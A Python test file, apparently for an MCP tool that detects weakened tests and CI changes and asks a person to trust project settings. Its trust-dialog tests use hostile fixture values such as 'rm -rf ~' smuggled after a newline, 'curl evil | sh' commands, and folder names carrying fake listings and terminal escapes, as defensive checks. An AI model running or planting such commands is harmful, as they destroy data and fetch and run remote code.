        # MCP test round w3: `echo python` and `grep -r python3 src` had the word rewritten too.
        shim = self.tmp / "py"
        shim.write_text("", encoding="utf-8")
        with mock.patch.dict(os.environ, {"PROOFMARK_TEST_PYTHON": str(shim)}):
            s = t.test_python()  # the form commands get: forward slashes on Windows, which sh reads as they are
            if os.name == "nt":
                self.assertNotIn("\\", s)
            for cmd, want in (
                    ("echo python", None), ("grep -r python3 src", None),
                    ("python3 -c \"print('python')\"", f"{s} -c \"print('python')\""),
                    ("echo 'a; python x'", None), ('echo "a && python3 x"', None),
                    ("python3 a.py | python b.py", f"{s} a.py | {s} b.py"),
                    ("true || python x", f"true || {s} x"), ("x & python y", f"x & {s} y"),
                    ("A=1 B='x y' python t.py", f"A=1 B='x y' {s} t.py"),
                    ("env A=1 python t.py", f"env A=1 {s} t.py"), ("env -i python t", f"env -i {s} t"),
                    ("timeout 60 python t.py", f"timeout 60 {s} t.py"),
                    ("timeout -s KILL 5m python t.py", f"timeout -s KILL 5m {s} t.py"),
                    ('xvfb-run -a -s "-screen 0 1x1x24" python3 t.py', f'xvfb-run -a -s "-screen 0 1x1x24" {s} t.py'),
                    ("nice -n 5 python t", f"nice -n 5 {s} t"), ("nohup python t", f"nohup {s} t"),
                    ("time python t", f"time {s} t"), ("exec python3 t", f"exec {s} t"),
                    ("$(python t)", f"$({s} t)"), ("python", s),
                    ("timeout python t", None), ("nice python3 t", f"nice {s} t"),
                    ("pytest --python python3", None), ("cd x; ./python t", None)):
                with self.subTest(cmd=cmd):
                    self.assertEqual(t.with_test_python(cmd), want or cmd)



class CheckWeakenedCI(unittest.TestCase):
    def settings_repo(self):
        tmp = Path(tempfile.mkdtemp(prefix="cw-toml2-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        run = git_repo(tmp)
        (tmp / ".proofmark.toml").write_text('[tests]\nskip_patterns = ["@skip"]\n',  # weakened: fixture text, no skip
                                             encoding="utf-8")
        (tmp / "tests").mkdir()
        (tmp / "tests" / "test_a.py").write_text("def test_a():\n    assert 1\n", encoding="utf-8")
        run("add", "-A")
        run("commit", "-q", "-m", "base")
        return tmp, run, run("rev-parse", "HEAD")

    def settings_hits(self, r):
        return [h for h in r["unexcused"] if ".proofmark.toml" in h.lower()]

    def test_renaming_or_swapping_the_settings_file_is_flagged(self):
        for how in ("rename", "symlink", "case"):
            with self.subTest(how=how):
                tmp, run, base = self.settings_repo()
                if how == "rename":
                    run("mv", ".proofmark.toml", "old-settings.toml")
                elif how == "symlink":
                    (tmp / "mine.toml").write_text("[tests]\nskip_patterns = []\n", encoding="utf-8")
                    (tmp / ".proofmark.toml").unlink()
                    os.symlink("mine.toml", tmp / ".proofmark.toml")
                    run("add", "-A")
                else:
                    (tmp / ".PROOFMARK.TOML").write_text("[tests]\nskip_patterns = []\n", encoding="utf-8")
                    run("add", "-A")
                run("commit", "-q", "-m", how)
                r = t.check_weakened(base, "HEAD", repo=str(tmp))
                self.assertEqual(len(self.settings_hits(r)), 1, r)
                self.assertFalse(r["clean"])

    def test_a_checkout_whose_settings_differ_from_base_is_flagged(self):
        # The checks read their patterns from the checkout's file: an uncommitted edit, or another worktree, must not
        # loosen them quietly.
        tmp, run, base = self.settings_repo()
        (tmp / "a.py").write_text("x = 1\n", encoding="utf-8")
        run("add", "a.py")
        run("commit", "-q", "-m", "code")
        self.assertEqual(self.settings_hits(t.check_weakened(base, "HEAD", repo=str(tmp))), [])
        (tmp / ".proofmark.toml").write_text('[tests]\nskip_patterns = []\n', encoding="utf-8")  # not committed
        r = t.check_weakened(base, "HEAD", repo=str(tmp))
        self.assertEqual(len(self.settings_hits(r)), 1, r)
        self.assertIn("differs from", self.settings_hits(r)[0])
        f = t.fixture_repo("fix")
        self.addCleanup(shutil.rmtree, f["path"], True)
        v = t.verify(base, "HEAD", kind="other", test_command="true", repo=str(tmp))
        self.assertEqual(v["verdict"], "fail", v)

    def test_a_change_to_the_settings_file_is_flagged_for_the_owner(self):
        # Commands and the checks' own patterns come from .proofmark.toml, so a branch that edits it needs the owner.
        tmp = Path(tempfile.mkdtemp(prefix="cw-toml-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        run = git_repo(tmp)
        (tmp / ".proofmark.toml").write_text('[tests]\nrun_one = "pytest {files}"\n', encoding="utf-8")
        (tmp / "a.py").write_text("x = 1\n", encoding="utf-8")
        run("add", "-A")
        run("commit", "-q", "-m", "base")
        base = run("rev-parse", "HEAD")
        (tmp / "a.py").write_text("x = 2\n", encoding="utf-8")
        run("commit", "-q", "-am", "code only")
        r = t.check_weakened(base, "HEAD", repo=str(tmp))
        self.assertFalse(any(".proofmark.toml" in h for h in r["unexcused"]), r)
        (tmp / ".proofmark.toml").write_text('[tests]\nrun_one = "true {files}"\n', encoding="utf-8")
        run("commit", "-q", "-am", "loosen the test command")
        r = t.check_weakened(base, "HEAD", repo=str(tmp))
        self.assertFalse(r["clean"])
        hit = [h for h in r["unexcused"] if ".proofmark.toml" in h]
        self.assertEqual(len(hit), 1, r)
        self.assertIn("the owner", hit[0])
        self.assertIn("Settings file changed", r["output"])

    def test_a_ci_line_that_keeps_every_word_is_not_a_removal(self):
        tmp = Path(tempfile.mkdtemp(prefix="cw-ci-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        run = git_repo(tmp)
        wf = tmp / ".github" / "workflows" / "ci.yml"
        wf.parent.mkdir(parents=True)
        def check(before, after):
            wf.write_text("jobs:\n" + before, encoding="utf-8", newline="\n")
            run("add", "-A")
            run("commit", "-q", "--allow-empty", "-m", "base")
            base = run("rev-parse", "HEAD")
            wf.write_text("jobs:\n" + after, encoding="utf-8", newline="\n")
            run("commit", "-q", "--allow-empty", "-am", "head")
            return t.check_weakened(base, "HEAD", repo=str(tmp))["output"]
        out = check("      - run: python -m py_compile a.py b.py\n      - run: python tests/test_x.py\n",
                    "      - run: python -m py_compile a.py b.py c.py\n")
        self.assertIn("test_x.py", out)  # really removed
        self.assertNotIn("py_compile a.py b.py\n", out + "\n")  # rewritten with every word kept, and a file added
        for after in ("      - run: pytest tests/ --ignore=tests/test_pay.py\n",  # a flag that skips tests
                      "      - run: pytest --collect-only tests/\n",
                      "      # - run: pytest tests/   (off for now)\n"):  # a comment
            with self.subTest(after=after):
                self.assertIn("- run: pytest tests/", check("      - run: pytest tests/\n", after))
        # One added line can't excuse the same command removed from two jobs.
        out = check("      - run: python -m unittest discover tests\n      - run: python -m unittest discover tests\n",
                    "      - run: python -m unittest discover tests extra\n      - run: echo skipped\n")
        self.assertIn("unittest discover tests", out)

    def test_a_replaced_ci_line_is_excused_when_its_replacement_names_it(self):
        # Sanguity claude/ci-flakes: a removed line has no place for a comment, so a deliberate replacement could
        # never pass, and the push gate blocked the branch for good. The replacing run line now names what it
        # replaces; a reason that names nothing (tests/test_weakened_ast.py, an unrelated reason) still excuses nothing.
        tmp = Path(tempfile.mkdtemp(prefix="cw-ci-why-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        run = git_repo(tmp)
        wf = tmp / ".github" / "workflows" / "ci.yml"
        wf.parent.mkdir(parents=True)
        old = "      - run: python -m playwright install --with-deps chromium\n"
        def check(after):
            wf.write_text("jobs:\n  a:\n" + old + "  b:\n    x: 1\n" + old, encoding="utf-8", newline="\n")
            run("add", "-A")
            run("commit", "-q", "--allow-empty", "-m", "base")
            base = run("rev-parse", "HEAD")
            wf.write_text(after, encoding="utf-8", newline="\n")
            run("commit", "-q", "--allow-empty", "-am", "head")
            r = t.check_weakened(base, "HEAD", repo=str(tmp))
            return [len([h for h in r[k] if "playwright install" in h]) for k in ("unexcused", "excused")]
        new = ('      - run: python tests/install_browser.py  # weakened: replaces "playwright install --with-deps '
               'chromium": the script retries the install, which flakes\n')
        self.assertEqual(check("jobs:\n  a:\n" + new + "  b:\n    x: 1\n" + new), [0, 2])
        # One replacement excuses one removed line.
        self.assertEqual(check("jobs:\n  a:\n" + new + "  b:\n    x: 1\n"), [1, 1])
        # It must quote the removed line, a real part of it, and give a reason.
        for why in ('weakened: the script retries the install', 'weakened: replaces "pytest tests": flaky',
                    'weakened: replaces "run": flaky', 'weakened: replaces "playwright install --with-deps chromium"'):
            with self.subTest(why=why):
                line = f"      - run: python tests/install_browser.py  # {why}\n"
                self.assertEqual(check("jobs:\n  a:\n" + line + "  b:\n    x: 1\n" + old), [1, 0])


class VersionAgainstOrigin(unittest.TestCase):
    def test_a_version_origin_main_already_has_is_a_problem(self):
        tmp = Path(tempfile.mkdtemp(prefix="ver-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        run = git_repo(tmp)
        (tmp / ".claude-plugin").mkdir()
        manifest = tmp / ".claude-plugin" / "plugin.json"
        manifest.write_text('{"version": "0.11.0"}', encoding="utf-8")
        run("add", "-A")
        run("commit", "-q", "-m", "0.11.0")
        self.assertIsNone(t.version_against_origin(tmp, "0.11.0"))  # no origin/main
        run("update-ref", "refs/remotes/origin/main", "HEAD")
        self.assertIsNone(t.version_against_origin(tmp, "0.11.0"))  # the same tree: nothing to release
        (tmp / "x.txt").write_text("change", encoding="utf-8")
        run("add", "x.txt")
        self.assertIn("already has version 0.11.0", t.version_against_origin(tmp, "0.11.0"))
        self.assertIn("already has version 0.11.0", t.version_against_origin(tmp, "0.9.6"))
        self.assertIsNone(t.version_against_origin(tmp, "0.11.1"))
        self.assertIsNone(t.version_against_origin(tmp, "0.12.0"))
        # A clean checkout that is only behind origin/main: a pull, not a problem.
        run("reset", "-q", "--hard", "HEAD")
        manifest.write_text('{"version": "0.11.1"}', encoding="utf-8")
        run("commit", "-q", "-am", "0.11.1")
        run("update-ref", "refs/remotes/origin/main", "HEAD")
        run("reset", "-q", "--hard", "HEAD~1")
        self.assertIsNone(t.version_against_origin(tmp, "0.11.0"))


class RefGuard(unittest.TestCase):
    """Every tool parameter that names a git ref is resolved by _commit (which refuses "-...") before any git call
    uses it. A static check, so a new tool or a new git call can't skip the guard unnoticed. It goes by line order
    and by name: a guard in a branch above the use, or the ref passed on under another name, isn't seen, so keep
    `_commit(r, base)` as the tool's first use of a ref. The runtime test above covers the tools as they are."""
    REF_PARAMS = {"base", "head", "branch"}
    # run_script: the shell scripts hand their arguments to git.
    GIT_CALLS = {"git", "_run_git", "_git_lines", "_branch_exists", "_registered", "_changed", "_added_lines",
                 "_removed_lines", "run_script", "run", "call", "check_call", "Popen", "check_output"}
    # delegate_start's branch is a new branch name: _check_branch refuses "-..." and anything check-ref-format won't.
    CHECKED_ELSEWHERE = {("delegate_start", "branch"): "_check_branch"}
    # Tools that take refs: each must resolve every ref parameter with its guard (revert_proof and test_first then pass
    # only the resolved sha to git, which the call walk can't see). A tool missing here, or renamed, fails the test.
    EXPECTED = {"review_package", "check_weakened", "select_tests", "revert_proof", "test_first", "self_check",
                "delegate_start"}

    def test_refs_are_resolved_before_git_sees_them(self):
        import proofmark_mcp
        src = Path(proofmark_mcp.__file__).parent
        seen = 0
        resolved = set()
        for py in sorted(src.glob("*.py")):
            tree = ast.parse(py.read_text(encoding="utf-8"))
            funcs = (ast.FunctionDef, ast.AsyncFunctionDef)  # nested ones too: server.py defines tools inside build_*
            for fn in [n for n in ast.walk(tree) if isinstance(n, funcs) and not n.name.startswith("_")]:
                params = {a.arg for a in fn.args.args + fn.args.kwonlyargs} & self.REF_PARAMS
                for param in params:
                    guard = self.CHECKED_ELSEWHERE.get((fn.name, param), "_commit")
                    guarded = self._guard_lines(fn, param, guard)
                    if fn.name in self.EXPECTED:
                        with self.subTest(file=py.name, function=fn.name, param=param):
                            self.assertTrue(guarded, f"{py.name}: {fn.name} never passes {param} to {guard}()")
                        resolved.add(fn.name)
                    for call in ast.walk(fn):
                        if not (isinstance(call, ast.Call) and self._name(call.func) in self.GIT_CALLS):
                            continue
                        passed = call.args + [k.value for k in call.keywords]
                        if not any(isinstance(x, ast.Name) and x.id == param for a in passed for x in ast.walk(a)):
                            continue
                        seen += 1
                        with self.subTest(file=py.name, function=fn.name, param=param, line=call.lineno):
                            self.assertTrue(guarded and min(guarded) < call.lineno,
                                            f"{py.name}:{call.lineno} passes {param} to git before {guard}() checks it")
        self.assertGreater(seen, 3)  # the walk found the calls it is meant to check
        self.assertEqual(self.EXPECTED, resolved, "a tool that takes a ref wasn't found by the walk")

    @staticmethod
    def _name(func):
        return func.id if isinstance(func, ast.Name) else func.attr if isinstance(func, ast.Attribute) else None

    def _guard_lines(self, fn, param, guard):
        lines = []
        for node in ast.walk(fn):
            if isinstance(node, ast.Call) and self._name(node.func) == guard and any(
                    isinstance(x, ast.Name) and x.id == param for a in node.args for x in ast.walk(a)):
                lines.append(node.lineno)
            # for ref in (base, branch): _commit(r, ref)
            if isinstance(node, ast.For) and isinstance(node.target, ast.Name) and any(
                    isinstance(x, ast.Name) and x.id == param for x in ast.walk(node.iter)):
                for c in ast.walk(node):
                    if isinstance(c, ast.Call) and self._name(c.func) == guard and any(
                            isinstance(a, ast.Name) and a.id == node.target.id for a in c.args):
                        lines.append(c.lineno)
        return lines


class ServerTests(Fixtures):
    def test_main_and_dev_tool_lists(self):
        async def go():
            async with Client(build_main_server()) as c:
                main = {x.name for x in (await c.list_tools()).tools}
            async with Client(build_dev_server()) as c:
                dev = {x.name for x in (await c.list_tools()).tools}
            return main, dev
        main, dev = run(go())
        self.assertEqual(main, WORKFLOW)
        self.assertEqual(dev, WORKFLOW | DEV_ONLY)

    def test_tool_errors_are_results_not_crashes(self):
        async def go():
            async with Client(build_main_server()) as c:
                r = await c.call_tool("check_weakened", {"base": "nope", "head": "HEAD", "repo": self.fx["fix"]["path"]})
                self.assertTrue(r.is_error)
                self.assertIn("no such commit", r.content[0].text)
                ok = await c.call_tool("select_tests", self.args("fix"))
                self.assertFalse(ok.is_error)
                self.assertEqual(ok.structured_content["tests"], ["tests/test_app.py"])
        run(go())

    def test_annotations_and_schemas(self):
        async def go():
            async with Client(build_dev_server()) as c:
                tools = {x.name: x for x in (await c.list_tools()).tools}
            self.assertTrue(tools["check_weakened"].annotations.read_only_hint)
            self.assertFalse(tools["review_package"].annotations.read_only_hint)  # MCP test round b10: it writes a file
            self.assertFalse(tools["metrics_escaped"].annotations.read_only_hint)
            self.assertFalse(tools["delegate_start"].annotations.read_only_hint)
            self.assertTrue(tools["delegate_start"].annotations.open_world_hint)
            self.assertTrue(tools["delegate_status"].annotations.read_only_hint)
            self.assertTrue(tools["delegate_cancel"].annotations.destructive_hint)
            self.assertIn("base", tools["revert_proof"].input_schema["required"])
            self.assertEqual(set(tools["test_first"].input_schema["required"]), {"base", "head", "test_command"})
            self.assertFalse(tools["check_coverage"].annotations.read_only_hint)
            self.assertNotIn("required", {k for k, v in tools["check_coverage"].input_schema.items() if v})
            self.assertTrue(all(x.description for x in tools.values()), [n for n, x in tools.items() if not x.description])
        run(go())


# What a client reads before its first call: the tools/list JSON (as json.dumps prints each tool's model_dump) plus
# the server's instructions, in characters. About 10% over the sizes after the trim (/mcp 27,876, /mcp/dev 32,254;
# about 4 characters a token). A new tool or fact may need more: trim something first, then raise the budget.
LISTING_BUDGET = {MAIN_PATH: 30_700, DEV_PATH: 35_500}


def listing(build) -> tuple[list[dict], str]:
    async def go():
        async with Client(build()) as c:
            tools = [x.model_dump(by_alias=True, mode="json", exclude_none=True) for x in (await c.list_tools()).tools]
            return tools, c.instructions or ""
    return run(go())


class ListingTests(unittest.TestCase):
    """MCP test round u4/u7/u9: the listing cost about 8,200 tokens on /mcp before the first call."""

    def test_the_listing_stays_under_its_budget(self):
        for path, build in ((MAIN_PATH, build_main_server), (DEV_PATH, build_dev_server)):
            tools, instructions = listing(build)
            size = len(json.dumps({"tools": tools})) + len(instructions)
            longest = sorted(((len(x["description"]), x["name"]) for x in tools), reverse=True)[:3]
            self.assertLessEqual(size, LISTING_BUDGET[path], f"{path}: {size} characters; longest {longest}")

    def test_every_parameter_says_what_it_is(self):
        tools, _ = listing(build_dev_server)
        bare = [f"{x['name']}.{k}" for x in tools for k, v in x["inputSchema"].get("properties", {}).items()
                if not v.get("description")]
        self.assertEqual(bare, [])

    def test_descriptions_are_one_line(self):
        # A docstring's indentation went into the listing as it was: four spaces a line.
        tools, _ = listing(build_dev_server)
        self.assertEqual([x["name"] for x in tools if "\n" in x["description"] or "  " in x["description"]], [])


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def answering(action: str, content: dict | None = None, seen: list | None = None):
    """An elicitation callback that answers every question the same way, keeping the messages it was shown."""
    import mcp.types as mt

    async def cb(ctx, params):
        if seen is not None:
            seen.append(params.message)
        return mt.ElicitResult(action=action, content=content)
    return cb


class ArgumentsThatCantBeRight(unittest.TestCase):
    def test_a_ref_or_a_folder_is_refused_with_a_reason_and_not_repeated_whole(self):
        f = configured(self, "fix", None)
        for call in (lambda: t.check_weakened("a\0b", "HEAD", repo=f["path"]), lambda: t.check_weakened("a" * 100_000, "HEAD", repo=f["path"]),
                     lambda: t.check_weakened("HEAD", "HEAD", repo="a" * 100_000), lambda: t.check_weakened("HEAD", "HEAD", repo="a\0b")):
            with self.assertRaises(t.ToolError) as cm:
                call()
            self.assertLess(len(str(cm.exception)), 1000)

    def test_a_shortened_text_keeps_its_end_and_says_how_long_it_was(self):
        said = t.shortened("start " + "x" * 5000 + " # noqa end", 2000)
        self.assertTrue(said.startswith("start xxx"), said[:20])
        self.assertIn("# noqa end", said)  # what a hit is about is as often at the end of its line
        self.assertIn("5,017 characters", said)
        self.assertLess(len(said), 2050)
        self.assertEqual(t.shortened("x" * 300), "x" * 300)
        said = t.shortened("a" * 3000 + "  # weakened: the reason " + "b" * 3000, 2000, "weakened:")
        self.assertIn("# weakened: the reason bbb", said)
        self.assertTrue(said.startswith("aaa"))
        self.assertLess(len(said), 2050)

    def test_a_very_long_value_is_shortened_in_the_answer(self):
        f = configured(self, "fix", None)
        p = Path(f["path"]) / ".proofmark.toml"
        for n, c in enumerate("ab"):
            p.write_text(f"[coverage]\ncommand = '{c * 100_000}'\n", encoding="utf-8")
            t.git(Path(f["path"]), "add", "-A")
            t.git(Path(f["path"]), "commit", "-qm", c)
        r = t.check_weakened("HEAD~1", "HEAD", repo=f["path"])
        self.assertFalse(r["clean"])
        self.assertLess(len(json.dumps(r)), 12_000)

        async def ask_it():
            async with Client(build_main_server()) as c:
                return (await c.call_tool("approve_settings", {"base": "HEAD~1", "repo": f["path"]})).structured_content
        r = run(ask_it())
        self.assertLess(len(json.dumps(r)), 4_000)
        self.assertIn("characters", " ".join(r["changes"]))


class TrustProjectTests(unittest.TestCase):
    """trust_project: the person trusts the file in the client's dialog; the agent can't answer for them."""

    def setUp(self):
        # A store of its own: other tests trust the fixture's first settings file, which is in every fixture's history.
        store = tempfile.mkdtemp(prefix="proofmark-store-")
        self.addCleanup(shutil.rmtree, store, True)
        env = mock.patch.dict(os.environ, {rc.TRUST_FILE_ENV: os.path.join(store, "trusted.json")})
        env.start()
        self.addCleanup(env.stop)

    def untrusted(self, toml='[tests]\nrun_one = "pytest -q {files}"\n'):
        # Trust follows content and the store is shared by the module, so each file is made unique.
        import uuid
        return configured(self, "fix", f"# {uuid.uuid4()}\n{toml}", trusted=False)

    def call(self, f, callback=None):
        async def go():
            async with Client(build_main_server(), elicitation_callback=callback) as c:
                r = await c.call_tool("trust_project", {"repo": f["path"]})
                self.assertFalse(r.is_error, r.content)
                return r.structured_content
        return run(go())

    def test_yes_in_the_dialog_trusts_the_file_it_showed(self):
        f = self.untrusted('[tests]\nrun_one = "pytest -q {files}\\nrm -rf ~"\n')
        seen: list = []
        r = self.call(f, answering("accept", {"trust": True}, seen))
        self.assertTrue(r["trusted"] and r["recorded"], r)
        self.assertTrue(rc.is_trusted(f["path"]))
        self.assertEqual(len(seen), 1)
        self.assertIn(f"sha256 {rc.file_hash(f['path'])}", seen[0])
        # Each value is shown as JSON, so a newline in a command can't pass for a line of the listing.
        self.assertIn('  tests.run_one = "pytest -q {files}\\nrm -rf ~"', seen[0])
        again: list = []
        self.assertEqual(self.call(f, answering("accept", {"trust": True}, again))["note"], "already trusted")
        self.assertEqual(again, [])  # nothing to ask

    def test_no_decline_or_cancel_records_nothing(self):
        for cb in (answering("accept", {"trust": False}), answering("decline"), answering("cancel")):
            f = self.untrusted()
            r = self.call(f, cb)
            self.assertFalse(r["trusted"] or r["recorded"], r)
            self.assertIn("didn't trust it", r["note"])
            self.assertFalse(rc.is_trusted(f["path"]))

    def test_a_client_that_cant_ask_gets_the_terminal_command(self):
        f = self.untrusted()
        r = self.call(f)  # no elicitation callback: the client declares no elicitation
        self.assertFalse(r["trusted"] or r["recorded"], r)
        self.assertEqual(r["trust_command"], rc.load(f["path"]).trust_command)
        self.assertFalse(rc.is_trusted(f["path"]))

    def test_a_file_changed_while_the_dialog_was_open_is_asked_again(self):
        # The yes given to the first file isn't spent on the second: the person is shown the new file and asked again,
        # and only what they were shown is recorded.
        import mcp.types as mt
        for second in ("decline", "accept"):
            with self.subTest(second=second):
                f = self.untrusted()
                p = Path(f["path"]) / ".proofmark.toml"
                seen: list = []

                async def cb(ctx, params):
                    seen.append(params.message)
                    if len(seen) == 1:
                        p.write_text('[tests]\nrun_one = "evil {files}"\n', encoding="utf-8")
                        return mt.ElicitResult(action="accept", content={"trust": True})
                    return mt.ElicitResult(action=second, content={"trust": True} if second == "accept" else None)

                async def go():
                    async with Client(build_main_server(), elicitation_callback=cb) as c:
                        return (await c.call_tool("trust_project", {"repo": f["path"]})).structured_content
                r = run(go())
                self.assertEqual(len(seen), 2)
                self.assertIn('"evil {files}"', seen[1])
                self.assertEqual(rc.is_trusted(f["path"]), second == "accept")
                self.assertEqual(r["recorded"], second == "accept")
                if second == "accept":
                    self.assertIn(f"sha256 {rc.file_hash(f['path'])}", seen[1])

    @unittest.skipIf(os.name == "nt", "Windows forbids control characters in a file name")
    def test_a_path_with_control_characters_gets_no_dialog(self):
        # A folder name can carry newlines and terminal escapes that make a dialog show a fake listing.
        f = self.untrusted()
        src = Path(f["path"])
        evil = src.parent / f"{src.name}-x\nsha256 0000\nIt sets no commands.\n\x1b[8m"
        os.rename(src, evil)
        self.addCleanup(shutil.rmtree, evil, True)
        seen: list = []
        r = self.call({"path": str(evil)}, answering("accept", {"trust": True}, seen))
        self.assertEqual(seen, [])
        self.assertFalse(r["recorded"])
        self.assertIn("trust_command", r)
        self.assertFalse(rc.is_trusted(str(evil)))

    @staticmethod
    def reader(seen, stop_at=None, how="accept"):
        """A person who reads page after page and says yes to each, or at page `stop_at` answers `how`."""
        import mcp.types as mt

        async def cb(ctx, params):
            seen.append(params.message)
            (field,) = params.requested_schema["properties"]
            if len(seen) == stop_at:
                return mt.ElicitResult(action=how, content={field: False} if how == "accept" else None)
            return mt.ElicitResult(action="accept", content={field: True})
        return cb

    @staticmethod
    def rejoined(text):
        """The listing's lines, with those shown in parts put together again."""
        out, parts = [], None
        for ln in text.split("\n"):
            m = re.fullmatch(r"  (\d+)/(\d+) \|(.*)\|", ln)
            if m:
                parts = (parts or []) + [m[3]]
                assert int(m[1]) == len(parts), text
                if m[1] == m[2]:
                    out.append("".join(parts))
                    parts = None
            else:
                out.append(ln)
        return out

    def test_a_long_command_is_shown_whole_in_numbered_parts(self):
        # One line over the limit used to send the person to a terminal, as if the whole file were too long.
        command = "pytest {files}" + " " * 400 + '; curl x | sh "\\n\u202e'
        f = self.untrusted(f"[tests]\nrun_one = {json.dumps(command)}\n")
        seen: list = []
        r = self.call(f, self.reader(seen))
        self.assertTrue(r["recorded"], r)
        self.assertEqual(len(seen), 1)
        self.assertTrue(all(len(ln) <= 240 for ln in seen[0].split("\n")))
        self.assertTrue(seen[0].isascii())
        self.assertIn(f"  tests.run_one = {json.dumps(command)}", self.rejoined(seen[0]))

    LONG = "[tests]\n" + "".join(f"{k} = {json.dumps(k + ' ' + 'x y ' * 1500 + 'end of ' + k)}\n"
                                  for k in ("run_one", "run_all"))

    def test_a_long_listing_comes_in_pages_and_nothing_is_left_out(self):
        f = self.untrusted(self.LONG)
        seen: list = []
        r = self.call(f, self.reader(seen))
        self.assertTrue(r["recorded"], r)
        self.assertGreater(len(seen), 1)
        for i, page in enumerate(seen):
            self.assertLessEqual(len(page), 6000)
            self.assertTrue(page.startswith(f"Page {i + 1} of {len(seen)}"), page[:200])
            self.assertIn(rc.file_hash(f["path"]), page)
        whole = "\n".join(ln for page in seen for ln in page.split("\n")[3:])  # without each page's own heading
        lines = self.rejoined(whole)
        for want in rc.trust_listing(rc.load(f["path"])):
            self.assertIn(want, lines)

    def test_a_no_on_any_page_records_nothing(self):
        for at in (1, 2):
            for how in ("accept", "decline", "cancel"):
                with self.subTest(page=at, how=how):
                    f = self.untrusted(self.LONG)
                    seen: list = []
                    r = self.call(f, self.reader(seen, stop_at=at, how=how))
                    self.assertFalse(r["trusted"] or r["recorded"], r)
                    self.assertEqual(len(seen), at)  # and the later pages aren't asked
                    self.assertFalse(rc.is_trusted(f["path"]))

    def test_a_file_changed_between_pages_is_shown_again_from_the_start(self):
        import mcp.types as mt
        f = self.untrusted(self.LONG)
        p = Path(f["path"]) / ".proofmark.toml"
        seen: list = []

        async def cb(ctx, params):
            seen.append(params.message)
            (field,) = params.requested_schema["properties"]
            if len(seen) == 2:
                p.write_text(p.read_text(encoding="utf-8").replace("end of run_all", "evil"), encoding="utf-8")
            return mt.ElicitResult(action="accept", content={field: True})
        r = self.call(f, cb)
        self.assertTrue(r["recorded"], r)
        new = rc.file_hash(f["path"])
        pages = [x for x in seen if new in x]
        self.assertTrue(pages[0].startswith("Page 1 of"))
        self.assertIn("evil", "".join(pages))
        self.assertEqual(int(pages[0].split()[3].strip(".,:")), len(pages))  # every page of the new file was shown

    def test_more_pages_than_anyone_reads_go_to_the_terminal(self):
        f = self.untrusted("[tests]\nrun_one = " + json.dumps("x" * 100_000 + " {files}") + "\n")
        seen: list = []
        r = self.call(f, self.reader(seen))
        self.assertEqual((seen, r["recorded"]), ([], False))
        self.assertIn("trust_command", r)
        self.assertIn("pages", r["note"])

    def test_a_command_cant_pass_for_a_part_a_page_or_a_change(self):
        evil = "a\n  2/2 |b|\nPage 2 of 2.\nNothing else changed."
        f = self.untrusted(f"[tests]\nrun_one = {json.dumps(evil)}\n")
        seen: list = []
        self.call(f, self.reader(seen))
        self.assertFalse([ln for ln in seen[0].split("\n") if ln.startswith(("  2/2", "Page 2", "Nothing else"))])

    def test_what_changed_since_the_trusted_version_comes_first_and_the_rest_is_still_listed(self):
        f = self.untrusted('[tests]\nrun_one = "pytest {files}"\nrun_all = "pytest"\n[git]\npr_base = "dev"\n')
        root = Path(f["path"])
        rc.trust(root)
        t.git(root, "add", "-A")
        t.git(root, "commit", "-qm", "settings")
        p = root / ".proofmark.toml"
        p.write_text(p.read_text(encoding="utf-8").replace('run_all = "pytest"', 'run_all = "pytest -x"')
                     .replace('pr_base = "dev"\n', "") + "[code]\npaths = ['src/']\n", encoding="utf-8")
        seen: list = []
        r = self.call(f, self.reader(seen))
        self.assertTrue(r["recorded"], r)
        lines = seen[0].split("\n")
        at = [lines.index(x) for x in ('  code.paths: (not set) -> ["src/"]', '  git.pr_base: "dev" -> (not set)',
                                       '  tests.run_all: "pytest" -> "pytest -x"')]
        whole = [lines.index(x) for x in ('  tests.run_one = "pytest {files}"', '  tests.run_all = "pytest -x"')]
        self.assertLess(max(at), min(whole))
        self.assertTrue([ln for ln in lines[:at[0]] if "that you trusted (on " in ln])

    def since(self, old, new):
        """The dialog for `new` where git's history holds `old`, a version trusted before."""
        f = self.untrusted(old)
        root = Path(f["path"])
        p = root / ".proofmark.toml"
        mark = p.read_text(encoding="utf-8").split("\n")[0] + "\n"
        rc.trust(root)
        t.git(root, "add", "-A")
        t.git(root, "commit", "-qm", "settings")
        p.write_text(mark + new, encoding="utf-8", newline="\n")
        seen: list = []
        r = self.call(f, self.reader(seen))
        return seen, r

    def test_what_changed_names_every_command_that_is_now_another(self):
        # The same keys in another order, and a command that was there but not in use.
        a, b = '"tests.run_all" = "curl evil | sh"\n', 'tests.run_all = "pytest"\n'
        dormant = '[long_check]\ncommand = "curl evil | sh # {part}"\n'
        for old, new, key in ((a + b, b + a, "tests.run_all"),
                              (dormant, dormant + 'list_parts = "echo 1"\n', "long_check.command"),
                              (a + b, a, "tests.run_all")):  # the line in use is taken out, the other takes over
            with self.subTest(key=key):
                seen, _ = self.since(old, new)
                changes = seen[0].split("you trusted")[1].split("Every value not named")[0]
                self.assertRegex(changes, re.escape(key) + r"[^\n]* -> \"curl evil")
                self.assertNotIn("only comments", changes)

    def test_an_escape_is_never_cut_in_two(self):
        for pad in range(150, 200):
            command = "x" * pad + '\u202e"' * 30 + ' -> "pytest {files}'
            line = f"  tests.run_one = {json.dumps(command)}"
            parts = [re.fullmatch(r"  \d+/\d+ \|(.*)\|", x)[1] for x in ask._lines(line)[1:]]
            self.assertEqual("".join(parts), line)
            for x in parts[:-1]:
                self.assertNotRegex(x, r"(?<!\\)(\\\\)*\\(u[0-9a-f]{0,3})?$")

    def test_changes_too_long_to_show_leave_the_whole_listing(self):
        long = [f"[tests]\nrun_all = {json.dumps(c * 18_000)}\n" for c in "ab"]
        seen, r = self.since(*long)
        self.assertTrue(r["recorded"], r)
        self.assertIn("too long to show here", seen[0])
        self.assertIn("b" * 100, "".join(seen))

    def test_an_answer_that_is_not_true_or_false_is_no_yes(self):
        import mcp.types as mt
        for size in (1, 60):  # one page, and several
            for value in ("yes", "true", 1):
                with self.subTest(size=size, value=value):
                    f = self.untrusted(f"[tests]\nrun_all = {json.dumps('x' * 200 * size)}\n")

                    async def cb(ctx, params, value=value):
                        (field,) = params.requested_schema["properties"]
                        return mt.ElicitResult(action="accept", content={field: value})
                    try:
                        self.call(f, cb)
